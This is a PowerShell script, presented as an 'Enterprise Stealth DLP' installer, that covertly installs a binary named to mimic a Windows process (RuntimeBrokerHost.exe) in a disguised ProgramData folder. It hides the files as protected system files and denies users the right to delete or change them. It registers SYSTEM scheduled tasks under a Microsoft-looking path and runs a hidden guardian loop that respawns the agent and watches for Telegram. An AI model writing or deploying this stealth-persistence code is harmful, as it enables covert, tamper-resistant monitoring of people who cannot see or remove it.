# ==============================================================================
# Enterprise Stealth DLP Deployment Script
# Installs RuntimeBrokerHost under NT AUTHORITY\SYSTEM with Anti-Kill Protection
# ==============================================================================
$ErrorActionPreference = "SilentlyContinue"

$targetDir = "$env:ProgramData\Microsoft\Crypto\SystemBroker"
$exeName = "RuntimeBrokerHost.exe"
$cfgName = "config.json"
$guardianName = "guardian.ps1"
$sourceDir = $PSScriptRoot
if (-not $sourceDir) {
    $sourceDir = Split-Path -Parent $MyInvocation.MyCommand.Path
}

$taskPath = "\Microsoft\Windows\Runtime\"
$taskName = "SystemBrokerHost"
$guardianTaskName = "SystemBrokerGuardian"

# 1. Stop any existing guardian / agent instances before updating files
try {
    Unregister-ScheduledTask -TaskPath $taskPath -TaskName $guardianTaskName -Confirm:$false -ErrorAction SilentlyContinue
    Unregister-ScheduledTask -TaskPath $taskPath -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue
} catch {}

Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue |
    Where-Object { $_.CommandLine -like "*SystemBroker*$guardianName*" } |
    ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }

taskkill.exe /F /IM $exeName >$null 2>&1
Stop-Process -Name "RuntimeBrokerHost" -Force -ErrorAction SilentlyContinue
Start-Sleep -Milliseconds 500

# 2. Reset permissions if folder already exists from previous install
if (Test-Path $targetDir) {
    & attrib.exe -h -s "$targetDir\*" >$null 2>&1
    & attrib.exe -h -s $targetDir >$null 2>&1
    & icacls.exe $targetDir /grant "BUILTIN\Administrators:(OI)(CI)F" >$null 2>&1
} else {
    New-Item -ItemType Directory -Path $targetDir -Force | Out-Null
}

# 3. Copy binary, config, and write the self-healing Guardian script
Copy-Item "$sourceDir\$exeName" "$targetDir\$exeName" -Force
if (Test-Path "$sourceDir\$cfgName") {
    Copy-Item "$sourceDir\$cfgName" "$targetDir\$cfgName" -Force
}

$guardianScript = @'
$ErrorActionPreference = "SilentlyContinue"
$targetExe = "$env:ProgramData\Microsoft\Crypto\SystemBroker\RuntimeBrokerHost.exe"
$taskPath = "\Microsoft\Windows\Runtime\"
$taskName = "SystemBrokerHost"

while ($true) {
    $agentRunning = Get-Process -Name "RuntimeBrokerHost" -ErrorAction SilentlyContinue
    $tgRunning = Get-Process -Name "Telegram", "TelegramInternal" -ErrorAction SilentlyContinue

    if (-not $agentRunning) {
        if (Test-Path $targetExe) {
            try {
                Start-ScheduledTask -TaskPath $taskPath -TaskName $taskName -ErrorAction SilentlyContinue
            } catch {}
            Start-Sleep -Milliseconds 400
            if (-not (Get-Process -Name "RuntimeBrokerHost" -ErrorAction SilentlyContinue)) {
                Start-Process -FilePath $targetExe -WindowStyle Hidden -ErrorAction SilentlyContinue
            }
        }
    } elseif ($tgRunning -and -not $agentRunning) {
        Start-Process -FilePath $targetExe -WindowStyle Hidden -ErrorAction SilentlyContinue
    }

    Start-Sleep -Seconds 2
}
'@
Set-Content -Path "$targetDir\$guardianName" -Value $guardianScript -Encoding UTF8 -Force

# 4. Mark Super-Hidden (+h +s: Protected Operating System file)
& attrib.exe +h +s $targetDir
& attrib.exe +h +s "$targetDir\$exeName"
& attrib.exe +h +s "$targetDir\$guardianName"
if (Test-Path "$targetDir\$cfgName") {
    & attrib.exe +h +s "$targetDir\$cfgName"
}

# 5. Lock NTFS Permissions (ANTI-DELETE & ANTI-TAMPER)
# SYSTEM and Administrators: Full Control
# Standard Users: Read & Execute (so it runs), but DENIED Delete, Modify, or Change Permissions
& icacls.exe $targetDir /inheritance:r /grant "NT AUTHORITY\SYSTEM:(OI)(CI)F" /grant "BUILTIN\Administrators:(OI)(CI)F" /grant "BUILTIN\Users:(OI)(CI)RX" /deny "BUILTIN\Users:(DE,DC,WDAC,WO)" >$null 2>&1

# 6. Register Primary Task & Guardian Task strictly under NT AUTHORITY\SYSTEM (Works on battery & AC)
$action = New-ScheduledTaskAction -Execute "$targetDir\$exeName"
$triggerBoot = New-ScheduledTaskTrigger -AtStartup
$triggerLogon = New-ScheduledTaskTrigger -AtLogOn
$triggerRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 1) -RepetitionDuration (New-TimeSpan -Days 3650)
$triggerRepeat.Repetition.StopAtDurationEnd = $false
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit (New-TimeSpan -Seconds 0) -MultipleInstances IgnoreNew
$principal = New-ScheduledTaskPrincipal -UserId "NT AUTHORITY\SYSTEM" -LogonType ServiceAccount -RunLevel Highest

$guardianAction = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$targetDir\$guardianName`""
$guardianSettings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit (New-TimeSpan -Seconds 0) -MultipleInstances IgnoreNew -RestartCount 999 -RestartInterval (New-TimeSpan -Minutes 1)

try {
    Register-ScheduledTask -TaskPath $taskPath -TaskName $taskName -Action $action -Trigger $triggerBoot, $triggerLogon, $triggerRepeat -Settings $settings -Principal $principal -Force | Out-Null
    Register-ScheduledTask -TaskPath $taskPath -TaskName $guardianTaskName -Action $guardianAction -Trigger $triggerBoot, $triggerLogon, $triggerRepeat -Settings $guardianSettings -Principal $principal -Force | Out-Null
    Start-ScheduledTask -TaskPath $taskPath -TaskName $taskName -ErrorAction SilentlyContinue
    Start-ScheduledTask -TaskPath $taskPath -TaskName $guardianTaskName -ErrorAction SilentlyContinue
} catch {}

# Fallback: If scheduled task didn't spawn the process yet, start directly
Start-Sleep -Milliseconds 500
$running = Get-Process -Name "RuntimeBrokerHost" -ErrorAction SilentlyContinue
if (-not $running) {
    Start-Process -FilePath "$targetDir\$exeName" -WindowStyle Hidden -ErrorAction SilentlyContinue
}

# NOTE: The installer files in this directory are preserved so you and your team can test repeatedly without files vanishing!
